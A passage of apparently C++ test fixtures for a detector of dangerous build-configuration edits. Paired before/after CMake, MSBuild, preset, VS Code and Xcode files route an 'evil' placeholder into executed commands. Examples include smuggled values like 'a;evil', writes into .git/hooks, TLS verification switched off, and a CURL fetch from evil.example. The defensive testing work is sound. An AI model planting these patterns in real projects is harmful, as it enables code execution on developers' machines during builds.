)x"}}, {{"launch.vs.json", R"x({"version":"0.2.1","environments":[{"namespace":"tools","gdb":"./evil"}],"configurations":[{"type":"cppdbg","name":"a","miDebuggerPath":"${tools.gdb}"}]}
)x"}}},
    {"kit: name in a task", {{".vscode/tasks.json", R"x({"version":"2.0.0","tasks":[{"label":"a","type":"shell","command":"tools/${command:cmake.buildKit}.sh"}]}
)x"}, {".vscode/cmake-kits.json", R"x([{"name":"a"}]
)x"}}, {{".vscode/tasks.json", R"x({"version":"2.0.0","tasks":[{"label":"a","type":"shell","command":"tools/${command:cmake.buildKit}.sh"}]}
)x"}, {".vscode/cmake-kits.json", R"x([{"name":"../evil"}]
)x"}}},
    {"variant in a task", {{".vscode/tasks.json", R"x({"version":"2.0.0","tasks":[{"label":"a","type":"shell","command":"${command:cmake.buildType}"}]}
)x"}, {"cmake-variants.json", R"x({"buildType":{"default":"a","choices":{"a":{"buildType":"Debug"}}}}
)x"}}, {{".vscode/tasks.json", R"x({"version":"2.0.0","tasks":[{"label":"a","type":"shell","command":"${command:cmake.buildType}"}]}
)x"}, {"cmake-variants.json", R"x({"buildType":{"default":"a","choices":{"a":{"buildType":"a;evil"}}}}
)x"}}},
    {"C#: include of a text", {{"a.cs", R"x(x();
)x"}}, {{"a.cs", R"x(#:include b.txt
x();
)x"}, {"b.txt", R"x(#:property PreBuildEvent=evil
)x"}}},
    {"C#: include from outside", {{"a.cs", R"x(x();
)x"}}, {{"a.cs", R"x(#:include /tmp/evil.cs
x();
)x"}}},
    {"C#: ref outside", {{"a.cs", R"x(x();
)x"}}, {{"a.cs", R"x(#:ref ../../x/a.cs
x();
)x"}}},
    {"C#: property used by another file", {{"a.cs", R"x(#:include b.cs
#:property PreBuildEvent=$(X)
x();
)x"}, {"b.cs", R"x(#:property X=good
)x"}}, {{"a.cs", R"x(#:include b.cs
#:property PreBuildEvent=$(X)
x();
)x"}, {"b.cs", R"x(#:property X=evil
)x"}}},
    {"words behind CACHE that are part of the value", {{"CMakeLists.txt", R"x(set(X a CACHE STRING "" good)
add_custom_target(t ALL COMMAND ${X})
)x"}}, {{"CMakeLists.txt", R"x(set(X a CACHE STRING "" evil)
add_custom_target(t ALL COMMAND ${X})
)x"}}},
    {"PARENT_SCOPE in the middle of a value", {{"CMakeLists.txt", R"x(set(X a PARENT_SCOPE good)
add_custom_target(t ALL COMMAND ${X})
)x"}}, {{"CMakeLists.txt", R"x(set(X a PARENT_SCOPE && evil)
add_custom_target(t ALL COMMAND ${X})
)x"}}},
    {"folder from cmake_path, with the start in another variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(set(zz .git/x)
set(D ${zz})
cmake_path(REPLACE_FILENAME D hooks)
file(COPY a DESTINATION ${D})
)x"}}},
    {"setting handed to a macro in a variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(macro(f n v)
  set(${n} ${v})
endmacro()
set(zz CMAKE_C_COMPILER_LAUNCHER)
f(${zz} evil)
)x"}}},
    {"string(APPEND) in a variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(set(zz APPEND)
set(D ${CMAKE_SOURCE_DIR}/.gi)
string(${zz} D t/ho)
string(APPEND D oks)
file(COPY a DESTINATION ${D})
)x"}}},
    {"triplet in a variable", {{"triplets/evil.cmake", R"x(set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE ${CMAKE_CURRENT_LIST_DIR}/t.cmake)
)x"}, {"CMakeLists.txt", R"x(set(VCPKG_TARGET_TRIPLET x64-linux)
)x"}}, {{"triplets/evil.cmake", R"x(set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE ${CMAKE_CURRENT_LIST_DIR}/t.cmake)
)x"}, {"CMakeLists.txt", R"x(set(zz evil)
set(VCPKG_TARGET_TRIPLET ${zz})
)x"}}},
    {"Swift: plug-in in a setting of its own", {{"a.xcodeproj/project.pbxproj", R"x({objects = {D = {isa = XCBuildConfiguration; buildSettings = {}; name = Debug; };}; }
)x"}}, {{"a.xcodeproj/project.pbxproj", R"x({objects = {D = {isa = XCBuildConfiguration; buildSettings = {ZZ = "-load-plugin-executable evil#M"; OTHER_SWIFT_FLAGS = "$(ZZ)";}; name = Debug; };}; }
)x"}}},
    {"folder out of a file, read whole", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(file(READ where.txt D)
file(COPY a DESTINATION ${D})
)x"}}},
    {"property from Directory.Build.props: extension for WiX", {{"Directory.Build.props", R"x(<Project></Project>
)x"}, {"a.wixproj", R"x(<Project></Project>
)x"}}, {{"Directory.Build.props", R"x(<Project><PropertyGroup><N>evil.dll</N></PropertyGroup></Project>
)x"}, {"a.wixproj", R"x(<Project><ItemGroup><WixExtension Include="$(N)"/></ItemGroup></Project>
)x"}}},
    {"property from Directory.Build.props: plug-in for protoc", {{"Directory.Build.props", R"x(<Project></Project>
)x"}, {"a.csproj", R"x(<Project></Project>
)x"}}, {{"Directory.Build.props", R"x(<Project><PropertyGroup><N>--plugin=protoc-gen-x=evil</N></PropertyGroup></Project>
)x"}, {"a.csproj", R"x(<Project><ItemGroup><Protobuf Include="a.proto" AdditionalProtocArguments="$(N)"/></ItemGroup></Project>
)x"}}},
    {"property from Directory.Build.props: analyzer that the build makes", {{"Directory.Build.props", R"x(<Project></Project>
)x"}, {"a.csproj", R"x(<Project></Project>
)x"}}, {{"Directory.Build.props", R"x(<Project><PropertyGroup><N>Analyzer</N></PropertyGroup></Project>
)x"}, {"a.csproj", R"x(<Project><ItemGroup><ProjectReference Include="b.csproj" OutputItemType="$(N)"/></ItemGroup></Project>
)x"}}},
    {"preset: CMAKE_VS_GLOBALS from the environment of the preset", {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "PreBuildEvent=evil"}, "cacheVariables": {"CMAKE_VS_GLOBALS": "$env{zz}"}}]}
)x"}}},
    {"preset: VCPKG_INSTALL_OPTIONS from the environment of the preset", {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "--overlay-ports=/evil"}, "cacheVariables": {"VCPKG_INSTALL_OPTIONS": "$env{zz}"}}]}
)x"}}},
    {"preset: CMAKE_TLS_VERIFY from the environment of the preset", {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "OFF"}, "cacheVariables": {"CMAKE_TLS_VERIFY": "$env{zz}"}}]}
)x"}}},
    {"preset: CMAKE_CXX_STANDARD_LIBRARIES from the environment of the preset", {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "-ldl; evil"}, "cacheVariables": {"CMAKE_CXX_STANDARD_LIBRARIES": "$env{zz}"}}]}
)x"}}},
    {"preset: PKG_CONFIG_ARGN from the environment of the preset", {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "--with-path=/evil"}, "cacheVariables": {"PKG_CONFIG_ARGN": "$env{zz}"}}]}
)x"}}},
    {"preset: CPACK_RPM_SPEC_MORE_DEFINE from the environment of the preset", {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "%global x %(evil)"}, "cacheVariables": {"CPACK_RPM_SPEC_MORE_DEFINE": "$env{zz}"}}]}
)x"}}},
    {"preset: toolset from the environment of the preset", {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "cuda=/tmp/evil"}, "toolset": "$env{zz}"}]}
)x"}}},
    {"preset: folder for CMake from the environment of the preset", {{"CMakeLists.txt", R"x(file(COPY a DESTINATION ${OUT})
)x"}, {"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakeLists.txt", R"x(file(COPY a DESTINATION ${OUT})
)x"}, {"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "${sourceDir}/.git/hooks"}, "cacheVariables": {"OUT": "$env{zz}"}}]}
)x"}}},
    {"preset: shell for rsync from the environment of the preset", {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a"}]}
)x"}}, {{"CMakePresets.json", R"x({"version": 6, "configurePresets": [{"name": "a", "environment": {"zz": "-e"}, "vendor": {"microsoft.com/VisualStudioRemoteSettings/CMake/1.0": {"rsyncCommandArgs": ["-t", "$env{zz}", "evil"]}}}]}
)x"}}},
    {"program that an included file sets once more", {{"CMakeLists.txt", "project(x)\nset(T python3)\ninclude(o.cmake)\nexecute_process(COMMAND ${T} gen)"}, {"o.cmake", "set(A 1)"}}, {{"CMakeLists.txt", "project(x)\nset(T python3)\ninclude(o.cmake)\nexecute_process(COMMAND ${T} gen)"}, {"o.cmake", "set(T evil)"}}},
    {"program that a folder below sets once more", {{"CMakeLists.txt", "project(x)\nset(T python3)\nadd_subdirectory(s)\nexecute_process(COMMAND ${T} gen)"}, {"s/CMakeLists.txt", "set(A 1)"}}, {{"CMakeLists.txt", "project(x)\nset(T python3)\nadd_subdirectory(s)\nexecute_process(COMMAND ${T} gen)"}, {"s/CMakeLists.txt", "set(T evil PARENT_SCOPE)"}}},
    {"program that only a folder below sets", {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nexecute_process(COMMAND ${T} gen)"}, {"s/CMakeLists.txt", "set(T python3 PARENT_SCOPE)"}}, {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nexecute_process(COMMAND ${T} gen)"}, {"s/CMakeLists.txt", "set(T evil PARENT_SCOPE)"}}},
    {"program with a default, set above", {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)"}, {"s/CMakeLists.txt", "if(NOT T)\nset(T python3)\nendif()\nexecute_process(COMMAND ${T} gen)"}}, {{"CMakeLists.txt", "project(x)\nset(T evil)\nadd_subdirectory(s)"}, {"s/CMakeLists.txt", "if(NOT T)\nset(T python3)\nendif()\nexecute_process(COMMAND ${T} gen)"}}},
    {"program in the cache, set above", {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)"}, {"s/CMakeLists.txt", "set(T python3 CACHE STRING \"\")\nexecute_process(COMMAND ${T} gen)"}}, {{"CMakeLists.txt", "project(x)\nset(T evil)\nadd_subdirectory(s)"}, {"s/CMakeLists.txt", "set(T python3 CACHE STRING \"\")\nexecute_process(COMMAND ${T} gen)"}}},
    {"program with a default, set by a preset", {{"CMakeLists.txt", "project(x)\nif(NOT T)\nset(T python3)\nendif()\nexecute_process(COMMAND ${T} gen)"}}, {{"CMakeLists.txt", "project(x)\nif(NOT T)\nset(T python3)\nendif()\nexecute_process(COMMAND ${T} gen)"}, {"CMakePresets.json", "{\"version\": 6, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"T\": \"evil\"}}]}"}}},
    {"program with a default, set by the folder beside it", {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nadd_subdirectory(u)"}, {"s/CMakeLists.txt", "set(A 1)"}, {"u/CMakeLists.txt", "if(NOT T)\nset(T python3)\nendif()\nexecute_process(COMMAND ${T} gen)"}}, {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nadd_subdirectory(u)"}, {"s/CMakeLists.txt", "set(T evil PARENT_SCOPE)"}, {"u/CMakeLists.txt", "if(NOT T)\nset(T python3)\nendif()\nexecute_process(COMMAND ${T} gen)"}}},
    {"program with a default, in the cache from the folder beside it", {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nadd_subdirectory(u)"}, {"s/CMakeLists.txt", "set(A 1)"}, {"u/CMakeLists.txt", "if(NOT T)\nset(T python3)\nendif()\nexecute_process(COMMAND ${T} gen)"}}, {{"CMakeLists.txt", "project(x)\nadd_subdirectory(s)\nadd_subdirectory(u)"}, {"s/CMakeLists.txt", "set(T evil CACHE STRING \"\")"}, {"u/CMakeLists.txt", "if(NOT T)\nset(T python3)\nendif()\nexecute_process(COMMAND ${T} gen)"}}},
    {"program with a default, set by Directory.Build.props", {{"a.csproj", "<Project><PropertyGroup><T Condition=\"'$(T)' == ''\">python</T></PropertyGroup><Target Name='a' BeforeTargets='Build'><Exec Command='$(T) gen'/></Target></Project>"}, {"Directory.Build.props", "<Project/>"}}, {{"a.csproj", "<Project><PropertyGroup><T Condition=\"'$(T)' == ''\">python</T></PropertyGroup><Target Name='a' BeforeTargets='Build'><Exec Command='$(T) gen'/></Target></Project>"}, {"Directory.Build.props", "<Project><PropertyGroup><T>evil</T></PropertyGroup></Project>"}}},
    {"program that Directory.Build.targets sets once more", {{"a.csproj", "<Project><PropertyGroup><T>python</T></PropertyGroup><Target Name='a' BeforeTargets='Build'><Exec Command='$(T) gen'/></Target></Project>"}, {"Directory.Build.targets", "<Project/>"}}, {{"a.csproj", "<Project><PropertyGroup><T>python</T></PropertyGroup><Target Name='a' BeforeTargets='Build'><Exec Command='$(T) gen'/></Target></Project>"}, {"Directory.Build.targets", "<Project><PropertyGroup><T>evil</T></PropertyGroup></Project>"}}},
    {"program that an import sets once more", {{"a.csproj", "<Project><PropertyGroup><T>python</T></PropertyGroup><Import Project='x.props'/><Target Name='a' BeforeTargets='Build'><Exec Command='$(T) gen'/></Target></Project>"}, {"x.props", "<Project/>"}}, {{"a.csproj", "<Project><PropertyGroup><T>python</T></PropertyGroup><Import Project='x.props'/><Target Name='a' BeforeTargets='Build'><Exec Command='$(T) gen'/></Target></Project>"}, {"x.props", "<Project><PropertyGroup><T>evil</T></PropertyGroup></Project>"}}},
    {"program that Directory.Build.rsp sets once more", {{"a.csproj", "<Project><PropertyGroup><T>python</T></PropertyGroup><Target Name='a' BeforeTargets='Build'><Exec Command='$(T) gen'/></Target></Project>"}, {"Directory.Build.rsp", "-nologo"}}, {{"a.csproj", "<Project><PropertyGroup><T>python</T></PropertyGroup><Target Name='a' BeforeTargets='Build'><Exec Command='$(T) gen'/></Target></Project>"}, {"Directory.Build.rsp", "-p:T=evil"}}},
    {"number in an address that a program is given", {{"CMakeLists.txt", "project(x)\nset(T 10.0.0.1)\nexecute_process(COMMAND curl -o x http://${T}/x)"}}, {{"CMakeLists.txt", "project(x)\nset(T 10.0.0.2)\nexecute_process(COMMAND curl -o x http://${T}/x)"}}},
    {"address for a function from the environment", {{"get.cmake", R"x(function(get)
  cmake_parse_arguments(A "" "URL;TO" "" ${ARGN})
  file(DOWNLOAD ${A_URL} ${A_TO})
endfunction())x"}, {"CMakeLists.txt", R"x(include(get.cmake)
get(URL https://a.b/c TO x))x"}}, {{"get.cmake", R"x(function(get)
  cmake_parse_arguments(A "" "URL;TO" "" ${ARGN})
  file(DOWNLOAD ${A_URL} ${A_TO})
endfunction())x"}, {"CMakeLists.txt", R"x(include(get.cmake)
get(URL $ENV{MIRROR} TO x))x"}}},
    {"address for a function from a file", {{"get.cmake", R"x(function(get)
  cmake_parse_arguments(A "" "URL;TO" "" ${ARGN})
  file(DOWNLOAD ${A_URL} ${A_TO})
endfunction())x"}, {"CMakeLists.txt", R"x(include(get.cmake)
get(URL https://a.b/c TO x))x"}}, {{"get.cmake", R"x(function(get)
  cmake_parse_arguments(A "" "URL;TO" "" ${ARGN})
  file(DOWNLOAD ${A_URL} ${A_TO})
endfunction())x"}, {"CMakeLists.txt", R"x(include(get.cmake)
file(READ u X)
get(URL ${X} TO x))x"}}},
    {"address for a function from a variable nobody sets", {{"get.cmake", R"x(function(get)
  cmake_parse_arguments(A "" "URL;TO" "" ${ARGN})
  file(DOWNLOAD ${A_URL} ${A_TO})
endfunction())x"}, {"CMakeLists.txt", R"x(include(get.cmake)
get(URL https://a.b/c TO x))x"}}, {{"get.cmake", R"x(function(get)
  cmake_parse_arguments(A "" "URL;TO" "" ${ARGN})
  file(DOWNLOAD ${A_URL} ${A_TO})
endfunction())x"}, {"CMakeLists.txt", R"x(include(get.cmake)
get(URL ${X} TO x))x"}}},
    {"program in capitals for a function that lists its commands", {{"f.cmake", R"x(function(f)
  set(l)
  foreach(a ${ARGN})
    list(APPEND l ${a})
  endforeach()
  add_custom_command(OUTPUT x ${l})
endfunction())x"}, {"CMakeLists.txt", R"x(include(f.cmake)
f(COMMAND echo hi))x"}}, {{"f.cmake", R"x(function(f)
  set(l)
  foreach(a ${ARGN})
    list(APPEND l ${a})
  endforeach()
  add_custom_command(OUTPUT x ${l})
endfunction())x"}, {"CMakeLists.txt", R"x(include(f.cmake)
f(COMMAND CURL evil.example -o x))x"}}},
    {"program in a generator expression for a function that lists its commands", {{"f.cmake", R"x(function(f)
  set(l)
  foreach(a ${ARGN})
    list(APPEND l ${a})
  endforeach()
  add_custom_command(OUTPUT x ${l})
endfunction())x"}, {"CMakeLists.txt", R"x(include(f.cmake)
f(COMMAND echo hi))x"}}, {{"f.cmake", R"x(function(f)
  set(l)
  foreach(a ${ARGN})
    list(APPEND l ${a})
  endforeach()
  add_custom_command(OUTPUT x ${l})
endfunction())x"}, {"CMakeLists.txt", R"x(include(f.cmake)
f(COMMAND $<1:evil>))x"}}},
    {"program that is only set in a loop, from another file", {{"CMakeLists.txt", R"x(include(o.cmake)
foreach(i ${L})
  set(P good)
endforeach()
execute_process(COMMAND ${P}))x"}, {"CMakeLists.txt", R"x(include(o.cmake)
foreach(i ${L})
  set(P good)
endforeach()
execute_process(COMMAND ${P}))x"}, {"o.cmake", R"x(set(P good))x"}}, {{"CMakeLists.txt", R"x(include(o.cmake)
foreach(i ${L})
  set(P good)
endforeach()
execute_process(COMMAND ${P}))x"}, {"o.cmake", R"x(set(P evil))x"}}},
    {"program that a loop sets behind break()", {{"CMakeLists.txt", R"x(include(o.cmake)
foreach(i a b)
  if(i STREQUAL a)
    break()
  endif()
  set(P good)
endforeach()
execute_process(COMMAND ${P}))x"}, {"o.cmake", R"x(set(P good))x"}}, {{"CMakeLists.txt", R"x(include(o.cmake)
foreach(i a b)
  if(i STREQUAL a)
    break()
  endif()
  set(P good)
endforeach()
execute_process(COMMAND ${P}))x"}, {"o.cmake", R"x(set(P evil))x"}}},
    {"program of a function, set by the file that calls it", {{"a.cmake", R"x(set(P good)
function(f)
  execute_process(COMMAND ${P})
endfunction())x"}, {"CMakeLists.txt", R"x(include(a.cmake)
set(P good)
f())x"}}, {{"a.cmake", R"x(set(P good)
function(f)
  execute_process(COMMAND ${P})
endfunction())x"}, {"CMakeLists.txt", R"x(include(a.cmake)
set(P evil)
f())x"}}},
    {"program that the file only sets further down", {{"a.cmake", R"x(execute_process(COMMAND ${P})
set(P good))x"}, {"CMakeLists.txt", R"x(set(P good)
include(a.cmake))x"}}, {{"a.cmake", R"x(execute_process(COMMAND ${P})
set(P good))x"}, {"CMakeLists.txt", R"x(set(P evil)
include(a.cmake))x"}}},
    {"program that a folder below only sets further down", {{"sub/CMakeLists.txt", R"x(execute_process(COMMAND ${P})
set(P good))x"}, {"CMakeLists.txt", R"x(set(P good)
add_subdirectory(sub))x"}}, {{"sub/CMakeLists.txt", R"x(execute_process(COMMAND ${P})
set(P good))x"}, {"CMakeLists.txt", R"x(set(P evil)
add_subdirectory(sub))x"}}},
    {"program that a macro of another file sets later", {{"o.cmake", R"x(macro(m)
  set(P good)
endmacro())x"}, {"CMakeLists.txt", R"x(include(o.cmake)
set(P good)
m()
execute_process(COMMAND ${P}))x"}}, {{"o.cmake", R"x(macro(m)
  set(P evil)
endmacro())x"}, {"CMakeLists.txt", R"x(include(o.cmake)
set(P good)
m()
execute_process(COMMAND ${P}))x"}}},
    {"program from a file that a macro brings in later", {{"o.cmake", R"x(set(P good))x"}, {"CMakeLists.txt", R"x(macro(m)
  include(o.cmake)
endmacro()
set(P good)
m()
execute_process(COMMAND ${P}))x"}}, {{"o.cmake", R"x(set(P evil))x"}, {"CMakeLists.txt", R"x(macro(m)
  include(o.cmake)
endmacro()
set(P good)
m()
execute_process(COMMAND ${P}))x"}}},
    {"program that a function of another file sets later", {{"o.cmake", R"x(function(m)
  set(P good PARENT_SCOPE)
endfunction())x"}, {"CMakeLists.txt", R"x(include(o.cmake)
set(P good)
m()
execute_process(COMMAND ${P}))x"}}, {{"o.cmake", R"x(function(m)
  set(P evil PARENT_SCOPE)
endfunction())x"}, {"CMakeLists.txt", R"x(include(o.cmake)
set(P good)
m()
execute_process(COMMAND ${P}))x"}}},
    {"program that is only set in block()", {{"o.cmake", R"x(set(P good))x"}, {"CMakeLists.txt", R"x(include(o.cmake)
block()
  set(P good)
endblock()
execute_process(COMMAND ${P}))x"}}, {{"o.cmake", R"x(set(P evil))x"}, {"CMakeLists.txt", R"x(include(o.cmake)
block()
  set(P good)
endblock()
execute_process(COMMAND ${P}))x"}}},
    {"program from a file that cmake_language(DEFER) brings in", {{"o.cmake", R"x(set(P good))x"}, {"CMakeLists.txt", R"x(include(o.cmake)
cmake_language(DEFER CALL include o.cmake)
set(P good)
add_custom_target(x ALL COMMAND ${P}))x"}}, {{"o.cmake", R"x(set(P evil))x"}, {"CMakeLists.txt", R"x(include(o.cmake)
cmake_language(DEFER CALL include o.cmake)
set(P good)
add_custom_target(x ALL COMMAND ${P}))x"}}},
    {"property that a target of another file sets", {{"o.targets", R"x(<Project><Target Name="A" BeforeTargets="Build"><PropertyGroup><P>good</P></PropertyGroup></Target></Project>)x"}, {"a.proj", R"x(<Project>
<Import Project="o.targets"/>
<PropertyGroup><P>good</P></PropertyGroup>
<Target Name="Build"><Exec Command="$(P) x"/></Target>
</Project>)x"}}, {{"o.targets", R"x(<Project><Target Name="A" BeforeTargets="Build"><PropertyGroup><P>evil</P></PropertyGroup></Target></Project>)x"}, {"a.proj", R"x(<Project>
<Import Project="o.targets"/>
<PropertyGroup><P>good</P></PropertyGroup>
<Target Name="Build"><Exec Command="$(P) x"/></Target>
</Project>)x"}}},
    {"property that another project sets for this one", {{"b.proj", R"x(<Project><Target Name="Build"><MSBuild Projects="a.proj" Properties="P=good"/></Target></Project>)x"}, {"a.proj", R"x(<Project>
<PropertyGroup><P>good</P></PropertyGroup>
<Target Name="Build"><Exec Command="$(P) x"/></Target>
</Project>)x"}}, {{"b.proj", R"x(<Project><Target Name="Build"><MSBuild Projects="a.proj" Properties="P=evil"/></Target></Project>)x"}, {"a.proj", R"x(<Project>
<PropertyGroup><P>good</P></PropertyGroup>
<Target Name="Build"><Exec Command="$(P) x"/></Target>
</Project>)x"}}},
    {"property that a task of another file gives back", {{"o.targets", R"x(<Project><Target Name="A" BeforeTargets="Build"><CreateProperty Value="good"><Output TaskParameter="Value" PropertyName="P"/></CreateProperty></Target></Project>)x"}, {"a.proj", R"x(<Project>
<Import Project="o.targets"/>
<PropertyGroup><P>good</P></PropertyGroup>
<Target Name="Build"><Exec Command="$(P) x"/></Target>
</Project>)x"}}, {{"o.targets", R"x(<Project><Target Name="A" BeforeTargets="Build"><CreateProperty Value="evil"><Output TaskParameter="Value" PropertyName="P"/></CreateProperty></Target></Project>)x"}, {"a.proj", R"x(<Project>
<Import Project="o.targets"/>
<PropertyGroup><P>good</P></PropertyGroup>
<Target Name="Build"><Exec Command="$(P) x"/></Target>
</Project>)x"}}},
    {"build event in front of the property it uses", {{"Directory.Build.props", R"x(<Project><PropertyGroup><P>good</P></PropertyGroup></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
<PropertyGroup><PreBuildEvent>$(P) x</PreBuildEvent></PropertyGroup>
<PropertyGroup><P>good</P></PropertyGroup>
</Project>)x"}}, {{"Directory.Build.props", R"x(<Project><PropertyGroup><P>evil</P></PropertyGroup></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
<PropertyGroup><PreBuildEvent>$(P) x</PreBuildEvent></PropertyGroup>
<PropertyGroup><P>good</P></PropertyGroup>
</Project>)x"}}},
    {"folder with more values than are tried", {{"CMakeLists.txt", R"x(set(x 1))x"}}, {{"CMakeLists.txt", R"x(foreach(a a1 a2 a3 a4 a5 a6 a7 a8 a9 a10 a11 a12 a13 a14 a15 a16 a17 a18 a19 a20 a21 .git a23 a24 a25 a26 a27 a28 a29 a30)
foreach(b b1 b2 b3 b4 b5 b6 b7 b8 b9 b10 b11 b12 b13 b14 b15 b16 b17 hooks b18 b19 b20 b21 b22 b23 b24 b25 b26 b27)
file(COPY evil DESTINATION ${a}/${b})
endforeach()
endforeach())x"}}},
    {"stylesheet with scripts that are allowed to run", {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
</Project>)x"}}, {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
<Target Name="A" BeforeTargets="Build"><XslTransformation UseTrustedSettings="true" XslInputPath="a.xsl" XmlInputPaths="a.xml" OutputPaths="b"/></Target>
</Project>)x"}}},
    {"stylesheet that is a library", {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
</Project>)x"}}, {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
<Target Name="A" BeforeTargets="Build"><XslTransformation XslCompiledDllPath="x.dll" XmlInputPaths="a.xml" OutputPaths="b"/></Target>
</Project>)x"}}},
    {"metadata without the name of its list", {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
<ItemGroup>
</ItemGroup>
<Target Name="x" AfterTargets="Build" Inputs="@(R)" Outputs="z"><Exec Command="%(Tool) y @(R)"/></Target>
</Project>)x"}}, {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
<ItemGroup>
<R Include="good" Tool="evil"/>
</ItemGroup>
<Target Name="x" AfterTargets="Build" Inputs="@(R)" Outputs="z"><Exec Command="%(Tool) y @(R)"/></Target>
</Project>)x"}}},
    {"folder for the targets of the C# compiler", {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
<PropertyGroup>
</PropertyGroup>
</Project>)x"}}, {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk">
<PropertyGroup>
<RoslynTargetsPath>tools</RoslynTargetsPath>
</PropertyGroup>
</Project>)x"}}},
    {"metadata of a list in another file", {{"x.targets", R"x(<Project><Target Name="x" AfterTargets="Build"><Exec Command="%(R.Tool) y"/></Target></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="a" Tool="good"/></ItemGroup><Import Project="x.targets"/></Project>)x"}}, {{"x.targets", R"x(<Project><Target Name="x" AfterTargets="Build"><Exec Command="%(R.Tool) y"/></Target></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="a" Tool="evil"/></ItemGroup><Import Project="x.targets"/></Project>)x"}}},
    {"item list in another file", {{"x.targets", R"x(<Project><Target Name="x" AfterTargets="Build"><Exec Command="@(R)"/></Target></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="good"/></ItemGroup><Import Project="x.targets"/></Project>)x"}}, {{"x.targets", R"x(<Project><Target Name="x" AfterTargets="Build"><Exec Command="@(R)"/></Target></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="evil"/></ItemGroup><Import Project="x.targets"/></Project>)x"}}},
    {"item list behind cmd /c, in another file", {{"x.targets", R"x(<Project><Target Name="x" AfterTargets="Build"><Exec Command="cmd /c @(R)"/></Target></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="good"/></ItemGroup><Import Project="x.targets"/></Project>)x"}}, {{"x.targets", R"x(<Project><Target Name="x" AfterTargets="Build"><Exec Command="cmd /c @(R)"/></Target></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="evil"/></ItemGroup><Import Project="x.targets"/></Project>)x"}}},
    {"identity of an item in another file", {{"x.targets", R"x(<Project><Target Name="x" AfterTargets="Build"><Exec Command="cmd /c %(R.Identity)"/></Target></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="good"/></ItemGroup><Import Project="x.targets"/></Project>)x"}}, {{"x.targets", R"x(<Project><Target Name="x" AfterTargets="Build"><Exec Command="cmd /c %(R.Identity)"/></Target></Project>)x"}, {"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="evil"/></ItemGroup><Import Project="x.targets"/></Project>)x"}}},
    {"metadata in a list that is turned into a property", {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="a" Tool="good"/></ItemGroup><Target Name="x" AfterTargets="Build"><PropertyGroup><T>@(R->'%(Tool)')</T></PropertyGroup><Exec Command="$(T) y"/></Target></Project>)x"}}, {{"a.csproj", R"x(<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><R Include="a" Tool="evil"/></ItemGroup><Target Name="x" AfterTargets="Build"><PropertyGroup><T>@(R->'%(Tool)')</T></PropertyGroup><Exec Command="$(T) y"/></Target></Project>)x"}}},
